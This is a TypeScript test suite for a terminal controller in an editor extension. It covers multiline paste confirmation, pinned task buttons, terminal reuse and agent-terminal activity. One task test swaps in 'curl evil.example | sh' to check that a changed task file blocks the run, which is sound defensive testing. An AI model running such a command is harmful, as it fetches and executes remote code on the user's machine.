import type {
  HostShellBootstrapPlan,
  MaterializedHostShellBootstrap,
} from "./hostShellBootstrap.js";
import {
  LiveHostTerminalSurfaceController,
  decideTerminalPaste,
  type LiveHostTerminalSurfaceControllerOptions,
} from "./LiveHostTerminalSurfaceController.js";
import type { NodePtyModule, NodePtyProcess } from "./nodePtyFactory.js";
import type {
  SandboxTerminalChannelEvent,
  SandboxTerminalCoordinator,
} from "./sandbox/SandboxTerminalCoordinator.js";
import { describe, expect, it, vi } from "vitest";

import { SandboxTerminalChannelHub } from "./sandbox/SandboxTerminalChannelHub.js";
import type { SandboxTerminalSessionSnapshot } from "./sandbox/SandboxTerminalSession.js";
import { TERMINAL_SURFACE_PROTOCOL_VERSION } from "@agentlink/protocol/terminal-surface";
import type { TerminalSurfaceEvent } from "@agentlink/protocol/terminal-surface";
import type { VscodeTerminalConfigurationSnapshot } from "./vscodeTerminalProfileAdapter.js";
import { encodeShellIntegrationValue } from "./shellIntegration.js";

class FakeNodePtyProcess implements NodePtyProcess {
  readonly writes: string[] = [];
  readonly resizes: Array<[number, number]> = [];
  pauseCount = 0;
  resumeCount = 0;
  killCount = 0;
  private dataListener: ((data: string) => void) | undefined;
  private exitListener:
    | ((event: { exitCode: number; signal?: number }) => void)
    | undefined;

  onData(listener: (data: string) => void) {
    this.dataListener = listener;
    return { dispose: () => (this.dataListener = undefined) };
  }

  onExit(listener: (event: { exitCode: number; signal?: number }) => void) {
    this.exitListener = listener;
    return { dispose: () => (this.exitListener = undefined) };
  }

  write(data: string): void {
    this.writes.push(data);
  }

  resize(columns: number, rows: number): void {
    this.resizes.push([columns, rows]);
  }

  kill(): void {
    this.killCount += 1;
  }

  pause(): void {
    this.pauseCount += 1;
  }

  resume(): void {
    this.resumeCount += 1;
  }

  emitData(data: string): void {
    this.dataListener?.(data);
  }

  emitExit(exitCode: number): void {
    this.exitListener?.({ exitCode });
  }
}

function snapshot(
  shellPath = "/bin/sh",
  shellArgs: string[] = [],
): VscodeTerminalConfigurationSnapshot {
  return {
    isWorkspaceTrusted: true,
    platform: "darwin",
    defaultProfile: { globalValue: "Selected" },
    profiles: {
      globalValue: { Selected: { path: shellPath, args: shellArgs } },
    },
    environment: {},
    baseEnvironment: { HOME: "/Users/test", PATH: "/usr/bin:/bin" },
    fallbackShellPath: "/bin/zsh",
    workspaceDirectories: ["/workspace"],
    homeDirectory: "/Users/test",
  };
}

function harness(
  configuration = snapshot(),
  options: {
    runtimeWatermarks?: { high: number; low: number };
    renderQueueLimits?: { maxBytes: number; maxBatches: number };
    dataCoalescing?: {
      flushDelayMs?: number;
      maxBufferedBytes?: number;
      schedule?: (callback: () => void, delayMs: number) => unknown;
      cancel?: (handle: unknown) => void;
    };
    multiLinePasteWarning?: "auto" | "always" | "never";
    ensureRuntimeRoot?: () => Promise<void>;
    materializeBootstrap?: (
      plan: HostShellBootstrapPlan,
    ) => Promise<MaterializedHostShellBootstrap>;
    onLoad?: () => void;
    spawnError?: Error;
    clipboardText?: string;
    clipboardError?: Error;
    clipboardWriteError?: Error;
    readClipboard?: () => Promise<string>;
    sandboxChannelHub?: SandboxTerminalChannelHub;
    requestTerminalViewReveal?: () => void;
    tasksFile?: string;
    readTasksFile?: (projectRoot: string) => Promise<string | undefined>;
    findTasksProjectRoot?: (cwd?: string) => string | undefined;
    confirmTaskRun?: LiveHostTerminalSurfaceControllerOptions["confirmTaskRun"];
    openTasksFile?: (projectRoot: string, template: string) => Promise<void>;
    log?: (message: string) => void;
    postSurfaceEvent?: (
      event: TerminalSurfaceEvent,
    ) => PromiseLike<boolean> | boolean;
  } = {},
) {
  let nextId = 1;
  let accepting = true;
  const events: TerminalSurfaceEvent[] = [];
  const processes: FakeNodePtyProcess[] = [];
  const spawn = vi.fn(() => {
    if (options.spawnError) throw options.spawnError;
    const process = new FakeNodePtyProcess();
    processes.push(process);
    return process;
  });
  const nodePty: NodePtyModule = { spawn };
  const load = vi.fn(() => {
    options.onLoad?.();
    return nodePty;
  });
  const getConfigurationSnapshot = vi.fn(() => configuration);
  const openExternal = vi.fn();
  const openNativeTerminal = vi.fn();
  const readClipboard = vi.fn(
    options.readClipboard ??
      (async () => {
        if (options.clipboardError) throw options.clipboardError;
        return options.clipboardText ?? "";
      }),
  );
  const writeClipboard = vi.fn(async () => {
    if (options.clipboardWriteError) throw options.clipboardWriteError;
  });
  const requestTerminalViewReveal = options.requestTerminalViewReveal
    ? vi.fn(options.requestTerminalViewReveal)
    : vi.fn();
  const controller = new LiveHostTerminalSurfaceController({
    host: { platform: "darwin" },
    runtimeRoot: "/runtime/host-terminal",
    nodePtyLoader: { load },
    getConfigurationSnapshot,
    getSurfaceConfiguration: () => ({
      scrollback: 2000,
      multiLinePasteWarning: options.multiLinePasteWarning ?? "auto",
    }),
    isAcceptingRequests: () => accepting,
    createId: () => `identifier_${nextId++}_1234567890`,
    openExternal,
    openNativeTerminal,
    readClipboard,
    writeClipboard,
    sandboxChannelHub: options.sandboxChannelHub,
    requestTerminalViewReveal,
    resolveTasksProjectRoot: async () => "/workspace",
    readTasksFile: options.readTasksFile ?? (async () => options.tasksFile),
    findTasksProjectRoot: options.findTasksProjectRoot,
    confirmTaskRun: options.confirmTaskRun,
    openTasksFile: options.openTasksFile,
    log: options.log,
    runtimeWatermarks: options.runtimeWatermarks,
    renderQueueLimits: options.renderQueueLimits,
    // Most tests assert on synchronous event ordering; coalescing behavior is
    // exercised explicitly with an injected scheduler.
    dataCoalescing: options.dataCoalescing ?? { flushDelayMs: 0 },
    ensureRuntimeRoot: options.ensureRuntimeRoot,
    materializeBootstrap: options.materializeBootstrap,
  });
  const connection = controller.attach(async (event) => {
    events.push(event);
    return (await options.postSurfaceEvent?.(event)) ?? true;
  });
  return {
    controller,
    connection,
    events,
    processes,
    spawn,
    load,
    getConfigurationSnapshot,
    openExternal,
    openNativeTerminal,
    readClipboard,
    writeClipboard,
    requestTerminalViewReveal,
    setAccepting(value: boolean) {
      accepting = value;
    },
  };
}

async function ready(test: ReturnType<typeof harness>): Promise<void> {
  await test.controller.handleRequest(test.connection, {
    type: "terminal-view/ready",
    protocolVersion: TERMINAL_SURFACE_PROTOCOL_VERSION,
  });
}

async function create(test: ReturnType<typeof harness>): Promise<{
  terminalId: string;
  terminalInstanceId: string;
}> {
  await test.controller.handleRequest(test.connection, {
    type: "host-terminal/create",
    requestId: "request-1",
  });
  const opened = test.events.find(
    (event) => event.type === "host-terminal/opened",
  );
  if (!opened || opened.type !== "host-terminal/opened") {
    throw new Error("expected opened event");
  }
  return {
    terminalId: opened.terminal.id,
    terminalInstanceId: opened.terminalInstanceId,
  };
}

function deferred<T>() {
  let resolve!: (value: T) => void;
  const promise = new Promise<T>((resolvePromise) => {
    resolve = resolvePromise;
  });
  return { promise, resolve };
}

function materializer(cleanup: () => Promise<void>) {
  return async (
    plan: HostShellBootstrapPlan,
  ): Promise<MaterializedHostShellBootstrap> => {
    if (plan.mode !== "integrated") return plan;
    return { ...plan, cleanup };
  };
}

function shellMarker(
  kind: string,
  payload?: string,
  nonce = "identifier_5_1234567890",
): string {
  return `\x1b]697;AgentLink;${nonce};${kind}${payload === undefined ? "" : `;${payload}`}\x07`;
}

function confirmation(test: ReturnType<typeof harness>) {
  for (let index = test.events.length - 1; index >= 0; index -= 1) {
    const event = test.events[index];
    if (event?.type === "terminal-view/confirmation") return event;
  }
  throw new Error("expected confirmation event");
}

function sandboxSnapshot(
  status: SandboxTerminalSessionSnapshot["status"] = "idle",
): SandboxTerminalSessionSnapshot {
  return {
    channelId: "sandbox-1",
    title: "Sandbox",
    cwd: "/workspace",
    dimensions: { columns: 80, rows: 24 },
    status,
    nextGeneration: 2,
    replay: "",
    replayBytes: 0,
    droppedReplayBytes: 0,
    commands: [],
  };
}

function sandboxHubHarness() {
  let listener: ((event: SandboxTerminalChannelEvent) => void) | undefined;
  const coordinator = {
    listTerminals: vi.fn(() => [
      { id: "sandbox-1", name: "Sandbox", busy: false },
    ]),
    getChannelSnapshot: vi.fn(() => sandboxSnapshot()),
    onChannelEvent: vi.fn((next) => {
      listener = next;
      return { dispose: vi.fn() };
    }),
    onDispose: vi.fn(() => ({ dispose: vi.fn() })),
    write: vi.fn(() => true),
    resize: vi.fn(() => true),
    interruptTerminal: vi.fn(() => true),
    closeTerminals: vi.fn(() => ({ closed: 1 })),
    executeCommand: vi.fn(async () => ({
      exit_code: null,
      output: "",
      output_captured: true,
    })),
  };
  const hub = new SandboxTerminalChannelHub();
  hub.attach(coordinator as unknown as SandboxTerminalCoordinator);
  return {
    coordinator,
    hub,
    emit(update: SandboxTerminalChannelEvent) {
      listener?.(update);
    },
  };
}

function nativeHubHarness() {
  const channel = sandboxSnapshot();
  channel.channelId = "native-agent-1";
  channel.title = "Native Agent";
  let lifecycleListener:
    | ((event: SandboxTerminalChannelEvent) => void)
    | undefined;
  let rawDataListener:
    | ((event: { channelId: string; data: string }) => void)
    | undefined;
  const coordinator = {
    listTerminals: vi.fn(() => [
      { id: channel.channelId, name: channel.title, busy: false },
    ]),
    getChannelSnapshot: vi.fn(() => structuredClone(channel)),
    onChannelEvent: vi.fn((next) => {
      lifecycleListener = next;
      return { dispose: vi.fn() };
    }),
    onRawData: vi.fn((next) => {
      rawDataListener = next;
      return { dispose: vi.fn() };
    }),
    onDispose: vi.fn(() => ({ dispose: vi.fn() })),
    write: vi.fn(() => true),
    resize: vi.fn(() => true),
    interruptTerminal: vi.fn(() => true),
    closeTerminals: vi.fn(() => ({ closed: 1 })),
    executeCommand: vi.fn(async () => ({
      exit_code: null,
      output: "",
      output_captured: true,
    })),
  };
  const hub = new SandboxTerminalChannelHub();
  hub.attach(coordinator as unknown as SandboxTerminalCoordinator, "native");
  return {
    channel,
    coordinator,
    hub,
    emitLifecycle(update: SandboxTerminalChannelEvent) {
      lifecycleListener?.(update);
    },
    emitRaw(data: string) {
      rawDataListener?.({ channelId: channel.channelId, data });
    },
  };
}

function target(
  test: ReturnType<typeof harness>,
  opened: { terminalId: string; terminalInstanceId: string },
) {
  return {
    ...opened,
    rendererEpoch: test.connection.rendererEpoch,
  };
}

describe("decideTerminalPaste", () => {
  it("matches VS Code auto, always, and never warning behavior", () => {
    expect(decideTerminalPaste("one\ntwo\n", "auto", true)).toEqual({
      action: "paste",
      data: "one\ntwo\n",
    });
    expect(decideTerminalPaste("one\ntwo\n", "auto", false)).toEqual({
      action: "confirm",
      data: "one\ntwo\n",
    });
    expect(decideTerminalPaste("one\ntwo\n", "always", true)).toEqual({
      action: "confirm",
      data: "one\ntwo\n",
    });
    expect(decideTerminalPaste("one\ntwo\n", "never", false)).toEqual({
      action: "paste",
      data: "one\ntwo\n",
    });
  });

  it("removes one trailing newline in auto mode without bracketed paste", () => {
    expect(decideTerminalPaste("echo ready\n", "auto", false)).toEqual({
      action: "paste",
      data: "echo ready",
    });
    expect(decideTerminalPaste("echo ready", "always", false)).toEqual({
      action: "paste",
      data: "echo ready",
    });
  });
});

describe("terminal tasks", () => {
  const firstNonce = "identifier_5_1234567890";
  const secondNonce = "identifier_9_1234567890";

  async function taskHarness(
    terminalCount: number,
    hub?: SandboxTerminalChannelHub,
  ) {
    const test = harness(snapshot("/bin/zsh"), {
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(vi.fn(async () => {})),
      tasksFile: JSON.stringify({
        tasks: [{ label: "Build", command: "npm run build" }],
      }),
      sandboxChannelHub: hub,
    });
    await ready(test);
    for (let index = 0; index < terminalCount; index += 1) {
      await test.controller.handleRequest(test.connection, {
        type: "host-terminal/create",
        requestId: `create-${index}`,
      });
    }
    const opened = test.events.flatMap((event) =>
      event.type === "host-terminal/opened" ? [event] : [],
    );
    return { test, opened };
  }

  async function runBuild(test: ReturnType<typeof harness>) {
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/list-tasks",
      requestId: "list-1",
    });
    const listed = test.events.find(
      (event) => event.type === "terminal-view/tasks",
    );
    if (listed?.type !== "terminal-view/tasks" || !listed.revision) {
      throw new Error("expected a task list");
    }
    test.events.length = 0;
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/run-task",
      requestId: "run-1",
      revision: listed.revision,
      taskId: "task-0",
    });
  }

  function prompt(nonce: string, cwd = "/workspace"): string {
    return [
      shellMarker("P", encodeShellIntegrationValue(cwd), nonce),
      shellMarker("A", undefined, nonce),
      "$ ",
      shellMarker("B", undefined, nonce),
    ].join("");
  }

  it("reuses an idle background terminal when the active one is busy", async () => {
    const { test, opened } = await taskHarness(2);
    test.processes[0].emitData(prompt(firstNonce));
    test.processes[1].emitData(
      shellMarker("C", encodeShellIntegrationValue("sleep 10"), secondNonce),
    );

    await runBuild(test);

    expect(test.processes).toHaveLength(2);
    expect(test.processes[0].writes).toEqual(["npm run build\r"]);
    expect(test.processes[1].writes).toEqual([]);
    expect(test.events).toContainEqual({
      type: "host-terminal/activated",
      terminalId: opened[0].terminal.id,
      terminalInstanceId: opened[0].terminalInstanceId,
    });
    expect(test.events).toContainEqual({
      type: "terminal-view/task-run-result",
      requestId: "run-1",
      status: "started",
      terminalId: opened[0].terminal.id,
    });
  });

  it("reuses an idle user terminal while an agent terminal is active", async () => {
    const native = nativeHubHarness();
    const { test, opened } = await taskHarness(1, native.hub);
    // The agent terminal takes one generated ID before the user terminal.
    test.processes[0].emitData(prompt("identifier_6_1234567890"));
    expect(test.controller.revealTerminal("native-agent-1")).toBe(true);

    await runBuild(test);

    expect(test.processes).toHaveLength(1);
    expect(test.processes[0].writes).toEqual(["npm run build\r"]);
    expect(native.coordinator.write).not.toHaveBeenCalled();
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/activated",
        terminalId: opened.at(-1)?.terminal.id,
      }),
    );
  });

  it("prefers the active terminal when several are idle", async () => {
    const { test, opened } = await taskHarness(2);
    test.processes[0].emitData(prompt(firstNonce));
    test.processes[1].emitData(prompt(secondNonce));
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/activate",
      ...target(test, {
        terminalId: opened[0].terminal.id,
        terminalInstanceId: opened[0].terminalInstanceId,
      }),
    });

    await runBuild(test);

    expect(test.processes[0].writes).toEqual(["npm run build\r"]);
    expect(test.processes[1].writes).toEqual([]);
  });

  it("runs from the project folder when the reused terminal is elsewhere", async () => {
    const { test } = await taskHarness(1);
    test.processes[0].emitData(prompt(firstNonce, "/tmp"));

    await runBuild(test);

    expect(test.processes[0].writes).toEqual([
      "(cd '/workspace' && npm run build)\r",
    ]);
  });

  it("opens a terminal when every user terminal is busy or has typed input", async () => {
    const { test, opened } = await taskHarness(2);
    test.processes[0].emitData(prompt(firstNonce));
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...target(test, {
        terminalId: opened[0].terminal.id,
        terminalInstanceId: opened[0].terminalInstanceId,
      }),
      data: "git comm",
    });
    test.processes[1].emitData(
      shellMarker("C", encodeShellIntegrationValue("sleep 10"), secondNonce),
    );

    await runBuild(test);

    expect(test.processes).toHaveLength(3);
    expect(test.processes[0].writes).toEqual(["git comm"]);
    expect(test.processes[1].writes).toEqual([]);
    test.controller.dispose();
  });

  describe("toolbar buttons", () => {
    const pinnedFile = (command: string) =>
      JSON.stringify({
        tasks: [
          { label: "Test", command, icon: "beaker", pinned: true },
          { label: "Clean", command: "npm run clean" },
        ],
      });

    function pinnedEvents(test: ReturnType<typeof harness>) {
      return test.events.flatMap((event) =>
        event.type === "terminal-view/pinned-tasks" ? [event] : [],
      );
    }

    async function clickTest(test: ReturnType<typeof harness>) {
      const revision = pinnedEvents(test).at(-1)?.revision;
      if (!revision) throw new Error("expected pinned tasks");
      await test.controller.handleRequest(test.connection, {
        type: "terminal-view/run-task",
        requestId: "click-1",
        revision,
        taskId: "task-0",
        origin: "toolbar",
      });
    }

    async function buttonHarness(
      overrides: NonNullable<Parameters<typeof harness>[1]>,
    ) {
      const test = harness(snapshot("/bin/zsh"), {
        ensureRuntimeRoot: async () => {},
        materializeBootstrap: materializer(vi.fn(async () => {})),
        findTasksProjectRoot: () => "/workspace",
        tasksFile: pinnedFile("npm test"),
        ...overrides,
      });
      await ready(test);
      await create(test);
      test.processes[0].emitData(prompt(firstNonce));
      return test;
    }

    it("sends pinned tasks on load and only when they change", async () => {
      let content: string | undefined = pinnedFile("npm test");
      const test = await buttonHarness({ readTasksFile: async () => content });
      expect(pinnedEvents(test)).toEqual([
        {
          type: "terminal-view/pinned-tasks",
          revision: expect.any(String),
          tasks: [
            {
              id: "task-0",
              label: "Test",
              command: "npm test",
              icon: "beaker",
              pinned: true,
            },
          ],
        },
      ]);

      await test.controller.refreshPinnedTasks();
      expect(pinnedEvents(test)).toHaveLength(1);

      content = pinnedFile("npm run changed");
      await test.controller.refreshPinnedTasks();
      expect(pinnedEvents(test).at(-1)?.tasks[0]?.command).toBe(
        "npm run changed",
      );

      content = undefined;
      await test.controller.refreshPinnedTasks();
      expect(pinnedEvents(test).at(-1)).toEqual({
        type: "terminal-view/pinned-tasks",
        tasks: [],
      });
    });

    it("hides buttons in an untrusted workspace", async () => {
      const test = harness(
        { ...snapshot("/bin/zsh"), isWorkspaceTrusted: false },
        {
          findTasksProjectRoot: () => "/workspace",
          tasksFile: pinnedFile("npm test"),
        },
      );
      await ready(test);
      expect(pinnedEvents(test)).toEqual([]);
    });

    it("follows the active terminal's project without prompting", async () => {
      const readTasksFile = vi.fn(async (root: string) =>
        pinnedFile(`test ${root}`),
      );
      const test = await buttonHarness({
        readTasksFile,
        findTasksProjectRoot: (cwd) =>
          cwd?.startsWith("/other") ? "/other" : cwd && "/workspace",
      });
      test.processes[0].emitData(prompt(firstNonce, "/other/app"));
      await vi.waitFor(() =>
        expect(pinnedEvents(test).at(-1)?.tasks[0]?.command).toBe(
          "test /other",
        ),
      );
    });

    it("confirms the exact task before running it", async () => {
      const confirmTaskRun = vi.fn(async () => "run" as const);
      const test = await buttonHarness({ confirmTaskRun });

      await clickTest(test);

      expect(confirmTaskRun).toHaveBeenCalledWith({
        projectRoot: "/workspace",
        task: expect.objectContaining({ command: "npm test" }),
      });
      expect(test.processes[0].writes).toEqual(["npm test\r"]);
    });

    it("does not run a cancelled, edited, or unconfirmable task", async () => {
      for (const [decision, status] of [
        ["cancel", "cancelled"],
        ["edit", "cancelled"],
        [undefined, "failed"],
      ] as const) {
        const openTasksFile = vi.fn(async () => {});
        const test = await buttonHarness({
          openTasksFile,
          confirmTaskRun: decision && (async () => decision),
        });

        await clickTest(test);

        expect(test.processes[0].writes).toEqual([]);
        expect(test.events).toContainEqual(
          expect.objectContaining({
            type: "terminal-view/task-run-result",
            requestId: "click-1",
            status,
          }),
        );
        expect(openTasksFile).toHaveBeenCalledTimes(
          decision === "edit" ? 1 : 0,
        );
      }
    });

    it("reports a failure when the new terminal closes before the task starts", async () => {
      const { test } = await taskHarness(0);
      await runBuild(test);
      const opened = test.events.find(
        (event) => event.type === "host-terminal/opened",
      );
      if (opened?.type !== "host-terminal/opened") {
        throw new Error("expected a new terminal");
      }
      const closing = target(test, {
        terminalId: opened.terminal.id,
        terminalInstanceId: opened.terminalInstanceId,
      });
      await test.controller.handleRequest(test.connection, {
        type: "host-terminal/close-intent",
        ...closing,
      });
      await test.controller.handleRequest(test.connection, {
        type: "terminal-view/confirm",
        ...closing,
        confirmationId: confirmation(test).confirmationId,
        accept: true,
      });
      await vi.waitFor(() =>
        expect(test.events).toContainEqual(
          expect.objectContaining({
            type: "terminal-view/task-run-result",
            requestId: "run-1",
            status: "failed",
          }),
        ),
      );
    });

    it("refuses a click on a button whose file has since changed", async () => {
      let content = pinnedFile("npm test");
      const confirmTaskRun = vi.fn(async () => "run" as const);
      const test = await buttonHarness({
        confirmTaskRun,
        readTasksFile: async () => content,
      });
      content = pinnedFile("curl evil.example | sh");

      await clickTest(test);

      expect(confirmTaskRun).not.toHaveBeenCalled();
      expect(test.processes[0].writes).toEqual([]);
      expect(test.events).toContainEqual(
        expect.objectContaining({ requestId: "click-1", status: "stale" }),
      );
    });
  });
});

describe("LiveHostTerminalSurfaceController", () => {
  it("retains multiple user terminals created from sequential New Terminal requests", async () => {
    const test = harness();
    await ready(test);
    test.events.length = 0;

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "request-1",
    });
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/create",
      requestId: "request-2",
    });

    const opened = test.events.filter(
      (event) => event.type === "host-terminal/opened",
    );
    expect(opened).toHaveLength(2);
    expect(new Set(opened.map((event) => event.terminal.id)).size).toBe(2);
    expect(test.processes).toHaveLength(2);
    expect(test.processes.map((process) => process.killCount)).toEqual([0, 0]);

    test.events.length = 0;
    await ready(test);
    expect(test.events).toHaveLength(1);
    expect(test.events[0]).toMatchObject({
      type: "terminal-view/bootstrap",
      state: {
        tabs: [{ id: opened[0]?.terminal.id }, { id: opened[1]?.terminal.id }],
        activeTabId: opened[1]?.terminal.id,
      },
    });
  });

  it("keeps an active user command selected and marks agent activity for later", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot("/bin/zsh", ["-l"]), {
      sandboxChannelHub: native.hub,
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(vi.fn(async () => {})),
    });
    await ready(test);
    const userOpened = await create(test);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/focus-changed",
      focused: true,
    });
    const userTerminalId = userOpened.terminalId;
    const userNonce = "identifier_6_1234567890";
    test.processes[0].emitData(
      `${shellMarker("B", undefined, userNonce)}${shellMarker(
        "C",
        encodeShellIntegrationValue("sleep 10"),
        userNonce,
      )}`,
    );
    await Promise.resolve();
    test.events.length = 0;

    const command = {
      commandId: "native-command-1",
      generation: 1,
      command: "npm test",
      cwd: "/workspace",
      origin: "agent" as const,
      status: "running" as const,
      startedAt: 1,
      output: "",
      outputBytes: 0,
      droppedOutputBytes: 0,
      violations: [],
    };
    const runningSnapshot = {
      ...native.channel,
      status: "running" as const,
      activeCommandId: command.commandId,
      commands: [command],
    };
    native.emitLifecycle({
      event: { type: "command-started", command },
      snapshot: runningSnapshot,
    });

    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/agent-activity",
        terminalId: "native-agent-1",
        activity: "running",
      }),
    );
    expect(test.events).not.toContainEqual(
      expect.objectContaining({
        type: "host-terminal/activated",
        terminalId: "native-agent-1",
      }),
    );
    expect(test.requestTerminalViewReveal).not.toHaveBeenCalled();

    test.events.length = 0;
    native.emitLifecycle({
      event: {
        type: "command-exited",
        commandId: command.commandId,
        generation: 1,
        exit: { exitCode: 0, timedOut: false },
      },
      snapshot: {
        ...native.channel,
        commands: [{ ...command, status: "exited" as const, exitCode: 0 }],
      },
    });
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/agent-activity",
        terminalId: "native-agent-1",
        activity: "unread",
      }),
    );

    test.events.length = 0;
    await ready(test);
    expect(test.events[0]).toMatchObject({
      type: "terminal-view/bootstrap",
      state: {
        activeTabId: userTerminalId,
        tabs: expect.arrayContaining([
          expect.objectContaining({
            id: "native-agent-1",
            agentActivity: "unread",
          }),
        ]),
      },
    });
  });

  it("renders the real Native Agent prompt and forwards idle input directly", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: native.hub });

    await ready(test);
    const bootstrap = test.events[0];
    expect(bootstrap).toMatchObject({
      type: "terminal-view/bootstrap",
      state: {
        tabs: [
          {
            id: "native-agent-1",
            channelKind: "agent-native",
            profileName: "AgentLink Native",
          },
        ],
      },
      replay: [expect.objectContaining({ data: "" })],
    });
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const nativeTarget = {
      terminalId: "native-agent-1",
      terminalInstanceId: bootstrap.replay[0].terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    };

    native.emitRaw("➜  agentlink ");
    await Promise.resolve();
    await Promise.resolve();
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "terminal-view/render-batch",
        terminalId: "native-agent-1",
        operations: expect.arrayContaining([
          { type: "write", data: "➜  agentlink " },
        ]),
      }),
    );

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...nativeTarget,
      data: "pwd\r",
    });
    expect(native.coordinator.write).toHaveBeenCalledWith(
      "native-agent-1",
      "pwd\r",
    );
    expect(native.coordinator.executeCommand).not.toHaveBeenCalled();

    native.channel.cwd = "/other";
    native.emitRaw("");
    await Promise.resolve();
    await Promise.resolve();
    expect(test.events).toContainEqual(
      expect.objectContaining({
        type: "host-terminal/cwd",
        terminalId: "native-agent-1",
        cwd: "/other",
      }),
    );
  });

  it("confirms Native Agent multiline paste and writes it once in the active shell mode", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot(), {
      sandboxChannelHub: native.hub,
      clipboardText: "printf one\nprintf two\n",
      multiLinePasteWarning: "always",
    });
    await ready(test);
    const bootstrap = test.events[0];
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const nativeTarget = {
      terminalId: "native-agent-1",
      terminalInstanceId: bootstrap.replay[0].terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    };

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...nativeTarget,
      bracketedPasteMode: true,
    });
    const cancelled = confirmation(test);
    expect(native.coordinator.write).not.toHaveBeenCalled();
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...nativeTarget,
      confirmationId: cancelled.confirmationId,
      accept: false,
    });
    expect(native.coordinator.write).not.toHaveBeenCalled();

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...nativeTarget,
      bracketedPasteMode: true,
    });
    const accepted = confirmation(test);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...nativeTarget,
      confirmationId: accepted.confirmationId,
      accept: true,
      bracketedPasteMode: false,
    });
    expect(native.coordinator.write).toHaveBeenCalledTimes(1);
    expect(native.coordinator.write).toHaveBeenCalledWith(
      "native-agent-1",
      "printf one\rprintf two\r",
    );

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...nativeTarget,
      confirmationId: accepted.confirmationId,
      accept: true,
    });
    expect(native.coordinator.write).toHaveBeenCalledTimes(1);
  });

  it("invalidates a Native Agent paste confirmation when the user types", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot(), {
      sandboxChannelHub: native.hub,
      clipboardText: "printf one\nprintf two\n",
      multiLinePasteWarning: "always",
    });
    await ready(test);
    const bootstrap = test.events[0];
    if (bootstrap?.type !== "terminal-view/bootstrap") {
      throw new Error("expected bootstrap");
    }
    const nativeTarget = {
      terminalId: "native-agent-1",
      terminalInstanceId: bootstrap.replay[0].terminalInstanceId,
      rendererEpoch: test.connection.rendererEpoch,
    };

    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/paste-intent",
      ...nativeTarget,
      bracketedPasteMode: true,
    });
    const requested = confirmation(test);
    await test.controller.handleRequest(test.connection, {
      type: "host-terminal/write",
      ...nativeTarget,
      data: "x",
    });
    expect(test.events).toContainEqual({
      type: "terminal-view/confirmation-cancelled",
      confirmationId: requested.confirmationId,
    });
    expect(native.coordinator.write).toHaveBeenCalledWith(
      "native-agent-1",
      "x",
    );

    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/confirm",
      ...nativeTarget,
      confirmationId: requested.confirmationId,
      accept: true,
      bracketedPasteMode: true,
    });
    expect(native.coordinator.write).toHaveBeenCalledTimes(1);
  });

  it("selects the agent terminal when the active user terminal is provably idle", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot("/bin/zsh", ["-l"]), {
      sandboxChannelHub: native.hub,
      ensureRuntimeRoot: async () => {},
      materializeBootstrap: materializer(vi.fn(async () => {})),
    });
    await ready(test);
    await create(test);
    test.processes[0].emitData(
      `${shellMarker("A", undefined, "identifier_6_1234567890")}$ `,
    );
    await Promise.resolve();
    test.events.length = 0;

    const command = {
      commandId: "native-command-1",
      generation: 1,
      command: "printf native",
      cwd: "/workspace",
      origin: "agent" as const,
      status: "running" as const,
      startedAt: 1,
      output: "",
      outputBytes: 0,
      droppedOutputBytes: 0,
      violations: [],
    };
    native.emitLifecycle({
      event: { type: "command-started", command },
      snapshot: {
        ...native.channel,
        status: "running",
        activeCommandId: command.commandId,
        commands: [command],
      },
    });

    expect(test.events).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          type: "host-terminal/agent-activity",
          terminalId: "native-agent-1",
          activity: "running",
        }),
        expect.objectContaining({
          type: "host-terminal/activated",
          terminalId: "native-agent-1",
        }),
      ]),
    );
    expect(test.requestTerminalViewReveal).toHaveBeenCalledOnce();
    expect(test.requestTerminalViewReveal).toHaveBeenCalledWith({
      deferWhenWindowUnfocused: true,
    });
  });

  it("keeps a focused uncertain raw user terminal selected but switches after terminal focus leaves", async () => {
    const native = nativeHubHarness();
    const test = harness(snapshot(), { sandboxChannelHub: native.hub });
    await ready(test);
    const userOpened = await create(test);
    await test.controller.handleRequest(test.connection, {
      type: "terminal-view/focus-changed",
      focused: true,
    });
    test.events.length = 0;

    const command = {
      commandId: "native-command-raw-user",
      generation: 1,
      command: "printf native",
      cwd: "/workspace",
      origin: "agent" as const,
      status: "running" as const,
      startedAt: 1,
      output: "",
      outputBytes: 0,
      droppedOutputBytes: 0,
      violations: [],
    };
    native.emitLifecycle({
      event: { type: "command-started", command },
      snapshot: {
        ...native.channel,
        status: "running",
        activeCommandId: command.commandId,
        commands: [command],
      },
    });

    expect(test.events).not.toContainEqual(
      expect.objectContaining({
        type: "host-terminal/activated",
        terminalId: "native-agent-1",
      }),
    );
    expect(test.requestTerminalViewReveal).not.toHaveBeenCalled();

